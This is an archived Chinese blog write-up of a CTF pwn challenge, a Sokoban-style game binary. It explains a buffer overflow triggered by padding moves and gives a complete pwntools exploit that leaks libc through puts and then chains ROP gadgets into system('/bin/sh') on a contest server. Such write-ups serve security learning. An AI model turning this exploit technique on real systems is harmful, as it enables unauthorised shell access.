---
title: 磐石行动高校赛2024 初赛 - 推箱子
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/07/25/box
published_at: '2024-07-25'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:35bc42387cefebc56562f0d5f66066091be8acaadb6cbf09467ea6694ba8b353
---

> **原文标题**：磐石行动高校赛2024 初赛 - 推箱子
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/07/25/box>
> **发布日期**：2024-07-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 小明写了一个推箱子小游戏，但有一点小问题。

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | off |
| strip | no |
| libc | 2.27-3ubuntu1.6 |

## 解题思路

简单的推箱子游戏，要求把箱子推到指定位置，完成后可以输入数据。
输入的长度的执行步骤的次数，可以通过 sw 这样的无效动作来刷高次数，从而引发缓冲区溢出，
打常规rop即可。

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './game'

def payload(lo:int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh)
    else:
        sh = remote('222.67.132.186', 21956)
    libc = ELF('/home/Rocket/glibc-all-in-one/libs/2.27-3ubuntu1.6_amd64/libc.so.6')
    elf = ELF(EXE)

    def genKey(leng:int) -> bytes:
        key = 'ddwwwwssdwwssassdwwwsssdww' # a right path to push boxes
        extend = key[:-2] + 'sw' * ((leng - len(key)) // 2) + key[-1]
        return extend.encode()

    gadgets = ROP(elf)
    ret = gadgets.ret.address
    rdi = gadgets.rdi.address
    sh.sendafter(b'move', genKey(0x5a0))
    sh.sendafter(b'name:', b'0'*0x578 + p64(rdi) + p64(elf.got['puts']) +
                 p64(elf.plt['puts']) + p64(elf.symbols['main']))

    putsLibc = u64(sh.recvline()[:6] + b'\0\0')
    libc.address = putsLibc - libc.symbols['puts']
    success(GOLD_TEXT(f'Leak libcBase: {libc.address:#x}'))

    sh.sendafter(b'move', genKey(0x5a0))
    sh.sendafter(b'name:', b'0'*0x578 + p64(rdi) + p64(next(libc.search(b'/bin/sh'))) +
                 p64(ret) + p64(libc.symbols['system']))

    sh.clean()
    sh.interactive()
```
